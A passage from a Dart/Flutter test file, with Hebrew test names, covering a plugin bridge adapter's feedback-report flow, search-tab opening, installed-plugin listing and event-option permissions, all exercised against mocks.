      await Settings.setValue<String>(
        SettingsRepository.keyErrorReportSenderEmail,
        '',
      );
    });

    test('details חסר → שגיאה, ואין דיאלוג ואין שליחה', () async {
      var confirmCalls = 0;
      var posted = false;
      final adapter = buildAdapter(
        onConfirm: (_, _) async {
          confirmCalls++;
          return true;
        },
        client: MockClient((_) async {
          posted = true;
          return http.Response('{}', 200);
        }),
      );

      await expectLater(
        adapter.execute('feedback', 'report', {'details': '   '}),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('details required'),
          ),
        ),
      );
      expect(confirmCalls, 0);
      expect(posted, isFalse);
    });

    test('ביטול בדיאלוג → cancelled ואין שליחה', () async {
      var posted = false;
      final adapter = buildAdapter(
        onConfirm: (_, _) async => false,
        client: MockClient((_) async {
          posted = true;
          return http.Response('{}', 200);
        }),
      );

      final result = await adapter.execute('feedback', 'report', {
        'details': 'התוסף קורס',
      });

      expect(result, 'cancelled');
      expect(posted, isFalse);
    });

    test('אישור → POST עם שדות התוסף, סוג לא מוכר הופך ל-other', () async {
      String? dialogTitle;
      String? dialogContent;
      late Map<String, dynamic> body;
      final adapter = buildAdapter(
        onConfirm: (title, content) async {
          dialogTitle = title;
          dialogContent = content;
          return true;
        },
        client: MockClient((request) async {
          body = jsonDecode(request.body) as Map<String, dynamic>;
          return http.Response('{"success":true}', 200);
        }),
      );

      final result = await adapter.execute('feedback', 'report', {
        'details': 'התוסף קורס',
        'reportType': 'nonsense',
      });

      expect(result, 'sent');
      expect(dialogTitle, 'שליחת דיווח למפתח התוסף');
      expect(dialogContent, contains('Test Plugin'));
      expect(dialogContent, contains('התוסף קורס'));
      expect(body['pluginUid'], 'test.plugin');
      expect(body['pluginName'], 'Test Plugin');
      expect(body['pluginVersion'], '1.0.0');
      expect(body['reportType'], 'other');
      expect(body['details'], 'התוסף קורס');
      expect(body.containsKey('reporterEmail'), isFalse);
    });

    test('פירוט ארוך נחתך ל-5000 תווים גם בתצוגה המקדימה', () async {
      String? dialogContent;
      late Map<String, dynamic> body;
      final adapter = buildAdapter(
        onConfirm: (_, content) async {
          dialogContent = content;
          return true;
        },
        client: MockClient((request) async {
          body = jsonDecode(request.body) as Map<String, dynamic>;
          return http.Response('{"success":true}', 200);
        }),
      );

      await adapter.execute('feedback', 'report', {'details': 'א' * 6000});

      expect((body['details'] as String).length, 5000);
      expect(dialogContent!.length, lessThan(600));
    });

    test('כתובת חוזרת נלקחת מהגדרות דיווח השגיאות כשלא נמסרה', () async {
      await Settings.setValue<String>(
        SettingsRepository.keyErrorReportSenderEmail,
        'user@example.com',
      );
      String? dialogContent;
      late Map<String, dynamic> body;
      final adapter = buildAdapter(
        onConfirm: (_, content) async {
          dialogContent = content;
          return true;
        },
        client: MockClient((request) async {
          body = jsonDecode(request.body) as Map<String, dynamic>;
          return http.Response('{"success":true}', 200);
        }),
      );

      await adapter.execute('feedback', 'report', {'details': 'משהו'});

      expect(body['reporterEmail'], 'user@example.com');
      expect(dialogContent, contains('user@example.com'));
    });

    test('כתובת שמורה בהגדרות גוברת על כתובת שנמסרה מהתוסף', () async {
      await Settings.setValue<String>(
        SettingsRepository.keyErrorReportSenderEmail,
        'saved@example.com',
      );
      late Map<String, dynamic> body;
      final adapter = buildAdapter(
        onConfirm: (_, _) async => true,
        client: MockClient((request) async {
          body = jsonDecode(request.body) as Map<String, dynamic>;
          return http.Response('{"success":true}', 200);
        }),
      );

      await adapter.execute('feedback', 'report', {
        'details': 'משהו',
        'reporterEmail': 'plugin@example.com',
      });

      expect(body['reporterEmail'], 'saved@example.com');
    });

    test('כתובת שנערכה בחלון האישור היא זו שנשלחת', () async {
      await Settings.setValue<String>(
        SettingsRepository.keyErrorReportSenderEmail,
        'old@example.com',
      );
      var plainConfirmCalls = 0;
      String? shownEmail;
      late Map<String, dynamic> body;
      final adapter = buildAdapter(
        onConfirm: (_, _) async {
          plainConfirmCalls++;
          return true;
        },
        // המשתמש מחליף את הכתובת בשדה שבחלון ואז מאשר.
        onSenderConfirm: (initialEmail) async {
          shownEmail = initialEmail;
          return 'new@example.com';
        },
        client: MockClient((request) async {
          body = jsonDecode(request.body) as Map<String, dynamic>;
          return http.Response('{"success":true}', 200);
        }),
      );

      await adapter.execute('feedback', 'report', {'details': 'משהו'});

      expect(plainConfirmCalls, 0);
      expect(shownEmail, 'old@example.com');
      expect(body['reporterEmail'], 'new@example.com');
      // כמו בדיווח על תקלה: כתובת תקינה שהוקלדה נשמרת לפעם הבאה.
      expect(
        Settings.getValue<String>(SettingsRepository.keyErrorReportSenderEmail),
        'new@example.com',
      );
    });

    test('כתובת שהתוסף מילא מראש נשלחת אך אינה נשמרת', () async {
      await Settings.setValue<String>(
        SettingsRepository.keyErrorReportSenderEmail,
        '',
      );
      late Map<String, dynamic> body;
      final adapter = buildAdapter(
        onConfirm: (_, _) async => true,
        // המשתמש אישר בלי לשנות את מה שהתוסף מילא.
        onSenderConfirm: (initialEmail) async => initialEmail,
        client: MockClient((request) async {
          body = jsonDecode(request.body) as Map<String, dynamic>;
          return http.Response('{"success":true}', 200);
        }),
      );

      await adapter.execute('feedback', 'report', {
        'details': 'משהו',
        'reporterEmail': 'plugin@example.com',
      });

      expect(body['reporterEmail'], 'plugin@example.com');
      expect(
        Settings.getValue<String>(SettingsRepository.keyErrorReportSenderEmail),
        '',
      );
    });

    test('תמונות מהדיאלוג נשלחות כ-attachments.images', () async {
      late Map<String, dynamic> body;
      final adapter = buildAdapter(
        onConfirm: (_, _) async => true,
        onImagesConfirm: () async => (
          email: '',
          images: [
            AppReportImage(
              bytes: Uint8List.fromList([1, 2, 3]),
              fileName: 'a.png',
              mimeType: 'image/png',
            ),
          ],
        ),
        client: MockClient((request) async {
          body = jsonDecode(request.body) as Map<String, dynamic>;
          return http.Response('{"success":true,"images":1}', 200);
        }),
      );

      final result = await adapter.execute('feedback', 'report', {
        'details': 'משהו',
      });

      expect(result, 'sent');
      expect(((body['attachments'] as Map)['images'] as List), hasLength(1));
    });

    test('ביטול בדיאלוג עם תמונות: cancelled ובלי שליחה', () async {
      var posted = false;
      final adapter = buildAdapter(
        onConfirm: (_, _) async => true,
        onImagesConfirm: () async => null,
        client: MockClient((_) async {
          posted = true;
          return http.Response('{}', 200);
        }),
      );

      expect(
        await adapter.execute('feedback', 'report', {'details': 'משהו'}),
        'cancelled',
      );
      expect(posted, isFalse);
    });

    test('כתובת לא תקינה מהחלון אינה נשלחת', () async {
      var posted = false;
      final adapter = buildAdapter(
        onConfirm: (_, _) async => true,
        onSenderConfirm: (_) async => 'foo@',
        client: MockClient((_) async {
          posted = true;
          return http.Response('{}', 200);
        }),
      );

      final result = await adapter.execute('feedback', 'report', {
        'details': 'משהו',
      });

      expect(result, 'cancelled');
      expect(posted, isFalse);
    });

    test('ביטול בחלון הכתובת אינו שולח', () async {
      var posted = false;
      final adapter = buildAdapter(
        onConfirm: (_, _) async => true,
        onSenderConfirm: (_) async => null,
        client: MockClient((_) async {
          posted = true;
          return http.Response('{}', 200);
        }),
      );

      final result = await adapter.execute('feedback', 'report', {
        'details': 'משהו',
      });

      expect(result, 'cancelled');
      expect(posted, isFalse);
    });

    test('כתובת מהתוסף משמשת רק כשאין כתובת שמורה', () async {
      await Settings.setValue<String>(
        SettingsRepository.keyErrorReportSenderEmail,
        '',
      );
      late Map<String, dynamic> body;
      final adapter = buildAdapter(
        onConfirm: (_, _) async => true,
        client: MockClient((request) async {
          body = jsonDecode(request.body) as Map<String, dynamic>;
          return http.Response('{"success":true}', 200);
        }),
      );

      await adapter.execute('feedback', 'report', {
        'details': 'משהו',
        'reporterEmail': 'plugin@example.com',
      });

      expect(body['reporterEmail'], 'plugin@example.com');
    });

    test('hasReporterEmail מחזירה קיום בלבד, בלי הכתובת', () async {
      final adapter = buildAdapter(
        onConfirm: (_, _) async => true,
        client: MockClient((_) async => http.Response('{}', 200)),
      );

      await Settings.setValue<String>(
        SettingsRepository.keyErrorReportSenderEmail,
        '',
      );
      expect(
        await adapter.execute('feedback', 'hasReporterEmail', {}),
        isFalse,
      );

      await Settings.setValue<String>(
        SettingsRepository.keyErrorReportSenderEmail,
        'user@example.com',
      );
      expect(await adapter.execute('feedback', 'hasReporterEmail', {}), isTrue);
    });

    test('דחייה קבועה (400) → חריגה מוחזרת לתוסף ולא נשמר בתור', () async {
      final queue = _InMemoryPluginReportQueue();
      final adapter = buildAdapter(
        onConfirm: (_, _) async => true,
        client: MockClient((_) async => http.Response('bad', 400)),
        queue: queue,
      );

      await expectLater(
        adapter.execute('feedback', 'report', {'details': 'משהו'}),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('400'),
          ),
        ),
      );
      expect(await queue.load(), isEmpty);
    });

    test('כשל זמני (500) → queued והדיווח נשמר בתור', () async {
      final queue = _InMemoryPluginReportQueue();
      final adapter = buildAdapter(
        onConfirm: (_, _) async => true,
        client: MockClient((_) async => http.Response('nope', 500)),
        queue: queue,
      );

      final result = await adapter.execute('feedback', 'report', {
        'details': 'משהו',
      });

      expect(result, 'queued');
      final queued = await queue.load();
      expect(queued.single.pluginUid, 'test.plugin');
      expect(queued.single.details, 'משהו');
    });

    test('מצב לא-מקוון עם תור כבוי → חריגה, בלי רשת ובלי תור', () async {
      await Settings.setValue<bool>(SettingsRepository.keyOfflineMode, true);
      await Settings.setValue<bool>(
        SettingsRepository.keyQueueErrorReportsWhenOffline,
        false,
      );
      addTearDown(() async {
        await Settings.setValue<bool>(SettingsRepository.keyOfflineMode, false);
        await Settings.setValue<bool>(
          SettingsRepository.keyQueueErrorReportsWhenOffline,
          true,
        );
      });

      var posted = false;
      final queue = _InMemoryPluginReportQueue();
      final adapter = buildAdapter(
        onConfirm: (_, _) async => true,
        client: MockClient((_) async {
          posted = true;
          return http.Response('{}', 200);
        }),
        queue: queue,
      );

      await expectLater(
        adapter.execute('feedback', 'report', {'details': 'משהו'}),
        throwsA(
          predicate(
            (e) => e.toString().contains('offline'),
            'message contains offline',
          ),
        ),
      );
      expect(posted, isFalse);
      expect(await queue.load(), isEmpty);
    });
  });

  group('PluginBridgeAdapter.reader.openSearchTab', () {
    late _CapturingTabsBloc tabsBloc;
    late PluginBridgeAdapter adapter;

    setUp(() {
      tabsBloc = _CapturingTabsBloc();
      adapter = PluginBridgeAdapter(
        _buildInstalledPlugin(permissions: const ['reader.open']),
        dependencies: PluginBridgeDependencies(
          historyBloc: _MockHistoryBloc(),
          tabsBloc: tabsBloc,
          navigationBloc: _MockNavigationBloc(),
          calendarCubit: _StubCalendarCubit(
            _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
          ),
          workspaceBloc: _MockWorkspaceBloc(),
          searchRepository: _MockSearchRepository(),
          personalNotesRepository: _MockPersonalNotesRepository(),
          bookOpenCoordinator: BookOpenCoordinator(
            tabsBloc: tabsBloc,
            historyBloc: _MockHistoryBloc(),
            navigationBloc: _MockNavigationBloc(),
          ),
          themePayloadBuilder: () => <String, dynamic>{},
          showConfirmDialog: ({required title, required content}) async => true,
          showWarningDialog: ({
            required title,
            required content,
            required subtitle,
          }) async => true,
        ),
        pluginRepository: _StubPluginRegistryRepository(),
      );
    });

    SearchingTab capturedSearchTab() {
      final addTab = tabsBloc.captured.whereType<AddTab>().first;
      return addTab.tab as SearchingTab;
    }

    test(
      'פותח טאב חיפוש עם השאילתה ומריץ אותה אוטומטית כברירת מחדל',
      () async {
        final response = await adapter.execute('reader', 'openSearchTab', {
          'query': 'ברכת המזון',
        });
        expect(response, isTrue);
        final tab = capturedSearchTab();
        expect(tab.queryController.text, 'ברכת המזון');
        expect(tab.autoRunInitialSearch, isTrue);
        final config = tab.searchBloc.state.configuration;
        expect(config.searchMode, SearchMode.advanced);
        expect(config.distance, 0);
        expect(config.proximityScope, SearchScope.wordDistance);
        expect(config.wordMatchMode, WordMatchMode.all);
        expect(config.wordMatchCount, 2);
        expect(tab.searchOptions, isEmpty);
        // החיפוש מופעל אוטומטית — השאילתה נכנסה ל-state. החיפוש עצמו
        // עובר דרך מנוע ה-Rust (sanitizeQuery), ולכן דורש build נייטיבי.
        await pumpEventQueue();
        expect(tab.searchBloc.state.searchQuery, 'ברכת המזון');
      },
      skip: engineReady ? false : searchEngineSkipReason,
    );

    test('autoSearch: false פותח עם השאילתה בשדה בלי להריץ חיפוש', () async {
      await adapter.execute('reader', 'openSearchTab', {
        'query': 'ברכת המזון',
        'autoSearch': false,
      });
      final tab = capturedSearchTab();
      expect(tab.autoRunInitialSearch, isFalse);
      expect(tab.queryController.text, 'ברכת המזון');
      await pumpEventQueue();
      expect(tab.searchBloc.state.searchQuery, isEmpty);
    });

    test('settings מעבירים מצב, מרחק ומדיניות התאמה לטאב', () async {
      // autoSearch: false — בודקים את מיפוי ההגדרות בלי להריץ חיפוש, כדי
      // שהטסט לא יהיה תלוי במנוע הנייטיבי.
      await adapter.execute('reader', 'openSearchTab', {
        'query': 'ואהבת לרעך',
        'autoSearch': false,
        'settings': {
          'mode': 'advanced',
          'distance': 2,
          'proximityScope': 'sameParagraph',
          'wordMatchMode': 'atLeast',
          'wordMatchCount': 3,
        },
      });
      final tab = capturedSearchTab();
      final config = tab.searchBloc.state.configuration;
      expect(config.searchMode, SearchMode.advanced);
      expect(config.distance, 2);
      expect(config.proximityScope, SearchScope.sameParagraph);
      expect(config.wordMatchMode, WordMatchMode.atLeast);
      expect(config.wordMatchCount, 3);
      expect(tab.searchOptions, isEmpty);
    });

    test(
      'settings.options נשמרים למסלול החיפוש הידני',
      () async {
        await adapter.execute('reader', 'openSearchTab', {
          'query': 'ואהבת לרעך',
          'autoSearch': false,
          'settings': {
            'mode': 'advanced',
            'options': {'קידומות דקדוקיות': true},
          },
        });
        final tab = capturedSearchTab();
        expect(tab.searchOptions, isNotEmpty);
        for (final options in tab.searchOptions.values) {
          expect(options['קידומות דקדוקיות'], isTrue);
        }
        expect(tab.useGlobalSearchOptions.value, isFalse);
        expect(tab.effectiveSearchOptions(), tab.searchOptions);
      },
      skip: engineReady ? false : searchEngineSkipReason,
    );

    test('שומר את העדפות תצוגת התוצאות של המשתמש', () async {
      SearchDefaults.saveSortOrderDefault(ResultsOrder.relevance);
      SearchDefaults.saveResultGroupingDefault(ResultGroupingMode.sameSection);
      addTearDown(() {
        SearchDefaults.saveSortOrderDefault(ResultsOrder.catalogue);
        SearchDefaults.saveResultGroupingDefault(ResultGroupingMode.none);
      });

      await adapter.execute('reader', 'openSearchTab', {
        'query': 'ברכת המזון',
        'autoSearch': false,
      });

      final config = capturedSearchTab().searchBloc.state.configuration;
      expect(config.sortBy, ResultsOrder.relevance);
      expect(config.resultGrouping, ResultGroupingMode.sameSection);
    });

    test(
      'settings.wordOptions נשמרים פר-מילה בטאב',
      () async {
        await adapter.execute('reader', 'openSearchTab', {
          'query': 'ואהבת לרעך',
          'settings': {
            'mode': 'advanced',
            'wordOptions': {
              'ואהבת_0': {'קידומות': true},
            },
          },
        });
        final tab = capturedSearchTab();
        expect(tab.searchOptions['ואהבת_0'], {'קידומות': true});
      },
      skip: engineReady ? false : searchEngineSkipReason,
    );

    test('settings מעבירים היקף ושלילה לטאב', () async {
      await adapter.execute('reader', 'openSearchTab', {
        'query': 'שבת',
        'autoSearch': false,
        'settings': {
          'negativeQuery': 'גוי',
          'categories': ['/הלכה'],
          'eras': ['ראשונים'],
        },
      });
      final tab = capturedSearchTab();
      final config = tab.searchBloc.state.configuration;
      final expected = ['/הלכה', FacetHelper.buildEraFacet('ראשונים')];
      // שני השדות יחד: searchScopeFacets מוצג בתפריט "היקף החיפוש",
      // ו-currentFacets הוא מה שהחיפוש שולח למנוע.
      expect(config.searchScopeFacets, expected);
      expect(config.currentFacets, expected);
      expect(tab.negativeQueryController.text, 'גוי');
    });

    for (final autoSearch in [false, true]) {
      for (final identity in [
        {'id': 10},
        {'bookUid': 'id:10'},
        {
          'bookUid': ' id:10 ',
          'id': 99,
          'bookId': 'שמות',
          'title': 'שמות',
          'type': 'pdf',
          'source': 'user',
        },
      ]) {
        test(
          'settings.books מאתר $identity עם autoSearch=$autoSearch',
          () async {
            final book = TextBook(id: 10, title: 'בראשית', topics: 'תנך, תורה');
            final category = Category(
              title: 'בדיקה',
              description: '',
              shortDescription: '',
              order: 0,
              subCategories: const [],
              books: [book],
              parent: null,
            );
            final library = Library(categories: [category]);
            category.parent = library;
            DataRepository.instance.library = Future.value(library);

            await adapter.execute('reader', 'openSearchTab', {
              'query': 'בראשית',
              'autoSearch': autoSearch,
              'settings': {
                'books': [
                  identity,
                ],
              },
            });
            expect(
              capturedSearchTab().searchBloc.state.searchScopeFacets.single,
              startsWith('/תנך/תורה/'),
            );

            final tab = capturedSearchTab();
            addTearDown(() async {
              await tab.searchBloc.close();
              tab.dispose();
            });
            await pumpEventQueue();
            expect(tab.autoRunInitialSearch, autoSearch);
            expect(
              tab.searchBloc.state.searchQuery,
              autoSearch ? 'בראשית' : '',
            );

            await expectLater(
              adapter.execute('reader', 'openSearchTab', {
                'query': 'בראשית',
                'settings': {
                  'books': [
                    {'id': 99},
                  ],
                },
              }),
              throwsA(
                isA<Exception>().having(
                  (e) => e.toString(),
                  'message',
                  contains('error.not_found'),
                ),
              ),
            );
            expect(tabsBloc.captured.whereType<AddTab>(), hasLength(1));
          },
          skip: autoSearch && !engineReady ? searchEngineSkipReason : false,
        );
      }
    }

    for (final autoSearch in [false, true]) {
      test('search.requested חוזר לטאב עם היקף ושלילה: $autoSearch', () async {
        final request = <String, dynamic>{
          'query': 'שבת קודש',
          'mode': 'advanced',
          'order': 'catalogue',
          'limit': 100,
          'distance': 2,
          'facets': ['/הלכה'],
          'negativeQuery': 'גוי זר',
          'proximityScope': 'wordDistance',
          'wordMatchMode': 'all',
          'grouping': 'none',
          'wordOptions': {
            'שבת_0': {'קידומות': true},
          },
          'negativeWordOptions': {
            'גוי_0': {'סיומות': true},
          },
          'alternativeWords': {
            '0': ['שבתות'],
          },
          'negativeAlternativeWords': {
            '0': ['נכרי'],
          },
          'customSpacing': {'0-1': '3'},
          'negativeCustomSpacing': {'0-1': '2'},
        };
        final settings = Map<String, dynamic>.of(request);
        final query = settings.remove('query');
        for (final key in ['order', 'limit', 'grouping']) {
          settings.remove(key);
        }
        await adapter.execute('reader', 'openSearchTab', {
          'query': query,
          'autoSearch': autoSearch,
          'settings': settings,
        });
        final tab = capturedSearchTab();
        addTearDown(() async {
          await tab.searchBloc.close();
          tab.dispose();
        });
        await pumpEventQueue();
        final state = tab.searchBloc.state;
        expect(tab.queryController.text, 'שבת קודש');
        expect(tab.negativeQueryController.text, 'גוי זר');
        expect(state.currentFacets, ['/הלכה']);
        expect(state.searchScopeFacets, ['/הלכה']);
        expect(tab.searchOptions['שבת_0'], {'קידומות': true});
        expect(tab.negativeSearchOptions['גוי_0'], {'סיומות': true});
        expect(tab.alternativeWords[0], ['שבתות']);
        expect(tab.negativeAlternativeWords[0], ['נכרי']);
        expect(tab.spacingValues, {'0-1': '3'});
        expect(tab.negativeSpacingValues, {'0-1': '2'});
        expect(state.searchQuery, autoSearch ? 'שבת קודש' : '');
        expect(state.negativeQuery, autoSearch ? 'גוי זר' : '');
      }, skip: engineReady ? false : searchEngineSkipReason);
    }

    test(
      'החיפוש האוטומטי רץ בהיקף ועם השלילה',
      () async {
        await adapter.execute('reader', 'openSearchTab', {
          'query': 'שבת',
          'settings': {
            'negativeQuery': 'גוי',
            'categories': ['/הלכה'],
          },
        });
        final tab = capturedSearchTab();
        await pumpEventQueue();
        final state = tab.searchBloc.state;
        expect(state.searchQuery, 'שבת');
        expect(state.negativeQuery, 'גוי');
        expect(state.currentFacets, ['/הלכה']);
      },
      skip: engineReady ? false : searchEngineSkipReason,
    );

    test('settings לא חוקיים נדחים בלי לפתוח טאב', () async {
      await expectLater(
        adapter.execute('reader', 'openSearchTab', {
          'query': 'ברכת המזון',
          'settings': {'unknownParam': 1},
        }),
        throwsA(isA<Exception>()),
      );
      expect(tabsBloc.captured.whereType<AddTab>(), isEmpty);
    });

    test(
      'wordOptions מפתח שאינו תואם לשאילתה נדחה',
      () async {
        await expectLater(
          adapter.execute('reader', 'openSearchTab', {
            'query': 'ואהבת לרעך',
            'settings': {
              'mode': 'advanced',
              'wordOptions': {
                'מילה_5': {'קידומות': true},
              },
            },
          }),
          throwsA(isA<Exception>()),
        );
        expect(tabsBloc.captured.whereType<AddTab>(), isEmpty);
      },
      skip: engineReady ? false : searchEngineSkipReason,
    );
  });

  // ---------------------------------------------------------------
  // plugin.listInstalled
  // ---------------------------------------------------------------
  group('plugin.listInstalled', () {
    late _StubPluginRegistryRepository repo;
    late PluginBridgeAdapter adapter;

    InstalledPlugin makePlugin({
      required String pluginId,
      required String name,
      required String version,
      bool enabled = true,
      bool showInTools = true,
      String? toolTabIconName,
      String sourceType = 'packaged',
    }) {
      return InstalledPlugin(
        pluginId: pluginId,
        name: name,
        version: version,
        installPath: '/',
        entrypointPath: 'index.html',
        enabled: enabled,
        pinned: false,
        showInTools: showInTools,
        sourceType: sourceType,
        manifest: PluginManifest(
          schemaVersion: 1,
          id: pluginId,
          name: name,
          version: version,
          description: '',
          author: '',
          homepage: '',
          entrypoint: 'index.html',
          minAppVersion: '1.0.0',
          sdkVersion: '1.x',
          permissions: const [],
          networkEnabled: false,
          networkAllowlist: const [],
          toolTabTitle: name,
          toolTabOrder: 1,
          defaultPinned: false,
          toolTabIconName: toolTabIconName,
          publishedDataTypes: const [],
        ),
        installedAt: DateTime(2026),
        updatedAt: DateTime(2026),
      );
    }

    setUp(() {
      repo = _StubPluginRegistryRepository();
      adapter = PluginBridgeAdapter(
        _buildInstalledPlugin(),
        dependencies: _buildNetworkDeps(),
        pluginRepository: repo,
      );
    });

    test('מחזיר את כל השדות הנדרשים לכל תוסף', () async {
      repo.installedPlugins = [
        makePlugin(
          pluginId: 'org.test.alpha',
          name: 'Alpha',
          version: '2.0.0',
          enabled: true,
          showInTools: true,
          toolTabIconName: 'calendar_24_regular',
        ),
      ];

      final result =
          await adapter.execute('plugin', 'listInstalled', {}) as List;

      expect(result, hasLength(1));
      final entry = result.first as Map<String, dynamic>;
      expect(entry['pluginId'], 'org.test.alpha');
      expect(entry['name'], 'Alpha');
      expect(entry['version'], '2.0.0');
      expect(entry['enabled'], isTrue);
      expect(entry['showInTools'], isTrue);
      expect(entry['sourceType'], 'packaged');
      expect(entry['toolTabIconName'], 'calendar_24_regular');
    });

    test('sourceType: תוסף פיתוח מדווח development', () async {
      repo.installedPlugins = [
        makePlugin(
          pluginId: 'org.test.dev',
          name: 'Dev',
          version: '1.0.0',
          sourceType: 'development',
        ),
      ];

      final result =
          await adapter.execute('plugin', 'listInstalled', {}) as List;

      expect(
        (result.first as Map<String, dynamic>)['sourceType'],
        'development',
      );
    });

    test(
      'toolTabIconName: שם אייקון לא קיים → fallback puzzle_piece_24_regular',
      () async {
        repo.installedPlugins = [
          makePlugin(
            pluginId: 'org.test.beta',
            name: 'Beta',
            version: '1.0.0',
            toolTabIconName: 'nonexistent_icon_name',
          ),
        ];

        final result =
            await adapter.execute('plugin', 'listInstalled', {}) as List;
        final entry = result.first as Map<String, dynamic>;

        expect(entry['toolTabIconName'], 'puzzle_piece_24_regular');
      },
    );

    test(
      'toolTabIconName: null במניפסט → fallback puzzle_piece_24_regular',
      () async {
        repo.installedPlugins = [
          makePlugin(
            pluginId: 'org.test.gamma',
            name: 'Gamma',
            version: '1.0.0',
            toolTabIconName: null,
          ),
        ];

        final result =
            await adapter.execute('plugin', 'listInstalled', {}) as List;
        final entry = result.first as Map<String, dynamic>;

        expect(entry['toolTabIconName'], 'puzzle_piece_24_regular');
      },
    );

    test('enabled=false ו-showInTools=false מוחזרים נכון', () async {
      repo.installedPlugins = [
        makePlugin(
          pluginId: 'org.test.delta',
          name: 'Delta',
          version: '0.1.0',
          enabled: false,
          showInTools: false,
        ),
      ];

      final result =
          await adapter.execute('plugin', 'listInstalled', {}) as List;
      final entry = result.first as Map<String, dynamic>;

      expect(entry['enabled'], isFalse);
      expect(entry['showInTools'], isFalse);
    });

    test('רשימה ריקה → מחזיר []', () async {
      repo.installedPlugins = [];

      final result =
          await adapter.execute('plugin', 'listInstalled', {}) as List;

      expect(result, isEmpty);
    });

    test('מספר תוספים — כולם מוחזרים', () async {
      repo.installedPlugins = [
        makePlugin(pluginId: 'a', name: 'A', version: '1.0.0'),
        makePlugin(pluginId: 'b', name: 'B', version: '2.0.0'),
      ];

      final result =
          await adapter.execute('plugin', 'listInstalled', {}) as List;

      expect(result, hasLength(2));
      expect(
        result.map((e) => (e as Map)['pluginId']),
        containsAll(['a', 'b']),
      );
    });

    test('סדר הרשימה נשמר כפי שמגיע מ-getAllPlugins ללא מיון נוסף', () async {
      repo.installedPlugins = [
        makePlugin(pluginId: 'zzz', name: 'ZPlugin', version: '1.0.0'),
        makePlugin(pluginId: 'aaa', name: 'APlugin', version: '1.0.0'),
        makePlugin(pluginId: 'mmm', name: 'MPlugin', version: '1.0.0'),
      ];

      final result =
          await adapter.execute('plugin', 'listInstalled', {}) as List;

      expect(
        result.map((e) => (e as Map)['pluginId']),
        orderedEquals(['zzz', 'aaa', 'mmm']),
      );
    });
  });

  group('events.setOptions', () {
    const pluginId = 'events.options.plugin';
    late _StubPluginRegistryRepository repository;
    late PluginBridgeAdapter adapter;

    setUp(() {
      repository = _StubPluginRegistryRepository()
        ..permissionGrants = {
          'events.subscribe:reader.selection_changed': true,
        };
      adapter = PluginBridgeAdapter(
        _buildInstalledPlugin(pluginId: pluginId),
        dependencies: PluginBridgeDependencies(
          historyBloc: _MockHistoryBloc(),
          tabsBloc: _StubTabsBloc(),
          navigationBloc: _MockNavigationBloc(),
          calendarCubit: _StubCalendarCubit(
            _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
          ),
          workspaceBloc: _MockWorkspaceBloc(),
          searchRepository: _MockSearchRepository(),
          personalNotesRepository: _MockPersonalNotesRepository(),
          bookOpenCoordinator: _MockBookOpenCoordinator(),
          themePayloadBuilder: () => <String, dynamic>{},
          showConfirmDialog: ({required title, required content}) async => true,
          showWarningDialog: ({
            required title,
            required content,
            required subtitle,
          }) async => true,
        ),
        pluginRepository: repository,
      );
      PluginRuntimeDispatcher.instance.registerController(
        pluginId,
        _RecordingWebViewController(),
      );
      addTearDown(() {
        PluginRuntimeDispatcher.instance.unregisterController(pluginId);
        adapter.dispose();
      });
    });

    Future<dynamic> setOptions(Map<String, dynamic> args) =>
        adapter.execute('events', 'setOptions', args);

    Matcher failsWith(String code) =>
        throwsA(predicate((e) => e.toString().contains(code)));

    test('נשמר למופע ונמחק בבקשה הפוכה', () async {
      expect(
        await setOptions({
          'topic': 'reader.selection_changed',
          'rawDivineNames': true,
        }),
        {'topic': 'reader.selection_changed', 'rawDivineNames': true},
      );
      expect(
        PluginRuntimeDispatcher.instance.rawDivineNamesTopicsOf(pluginId),
        {'reader.selection_changed'},
      );
      await setOptions({
        'topic': 'reader.selection_changed',
        'rawDivineNames': false,
      });
      expect(
        PluginRuntimeDispatcher.instance.rawDivineNamesTopicsOf(pluginId),
        isEmpty,
      );
    });

    test('פרמטרים לא תקינים ונושא שאינו נושא מנוי', () async {
      await expectLater(
        setOptions({
          'topic': 'reader.selection_changed',
          'rawDivineNames': 'true',
        }),
        failsWith('error.invalid_params'),
      );
      await expectLater(
        setOptions({'rawDivineNames': true}),
        failsWith('error.invalid_params'),
      );
      await expectLater(
        setOptions({
          'topic': 'contextMenu.itemClicked',
          'rawDivineNames': true,
        }),
        failsWith('error.invalid_params'),
      );
      await expectLater(
        adapter.execute('events', 'subscribe', const {}),
        failsWith('error.unknown_method'),
      );
    });

    test('בלי הרשאת events.subscribe לנושא — forbidden', () async {
      await expectLater(
        setOptions({'topic': 'settings.changed', 'rawDivineNames': true}),
        failsWith('error.forbidden'),
      );
      expect(
        PluginRuntimeDispatcher.instance.rawDivineNamesTopicsOf(pluginId),
        isEmpty,
      );
      // הרשאת בסיס אינה דורשת הענקה.
      await setOptions({'topic': 'theme.changed', 'rawDivineNames': true});
    });

    test('בקשה שהסתיימה אחרי טעינה מחדש אינה חלה על הדף החדש', () async {
      repository.permissionGate = Completer<void>();
      final pending = setOptions({
        'topic': 'reader.selection_changed',
        'rawDivineNames': true,
      });
      PluginRuntimeDispatcher.instance.resetEventOptions(pluginId);
      repository.permissionGate!.complete();
      await expectLater(pending, failsWith('error.unavailable'));
      expect(
        PluginRuntimeDispatcher.instance.rawDivineNamesTopicsOf(pluginId),
        isEmpty,
      );
    });

    for (final replaceInstance in [false, true]) {
      test(
        'boot options stop after ${replaceInstance ? "instance replacement" : "navigation"} during permission lookup',
        () async {
          final dispatcher = PluginRuntimeDispatcher.instance;
          final gate = Completer<void>();
          repository.permissionGate = gate;
          var current = true;
          final options = [
            {'topic': 'reader.selection_changed', 'rawDivineNames': true},
            {'topic': 'theme.changed', 'rawDivineNames': true},
          ];
          final pending = adapter.applyBootEventOptions(
            options,
            isCurrent: () => current,
          );
          try {
            current = false;
            if (replaceInstance) {
              dispatcher.unregisterController(pluginId);
              dispatcher.registerController(
                pluginId,
                _RecordingWebViewController(),
              );
            }
            gate.complete();
            await pending;
            expect(dispatcher.rawDivineNamesTopicsOf(pluginId), isEmpty);

            await adapter.applyBootEventOptions(options, isCurrent: () => true);
            expect(dispatcher.rawDivineNamesTopicsOf(pluginId), {
              'reader.selection_changed',
              'theme.changed',
            });
          } finally {
            if (!gate.isCompleted) gate.complete();
            await pending;
            repository.permissionGate = null;
          }
        },
      );
    }

    test('אפשרויות מה-boot חלות לפני מסירת האירוע שהעיר את התוסף', () async {
      const lazyId = 'events.options.lazy';
      const topic = 'reader.selection_changed';
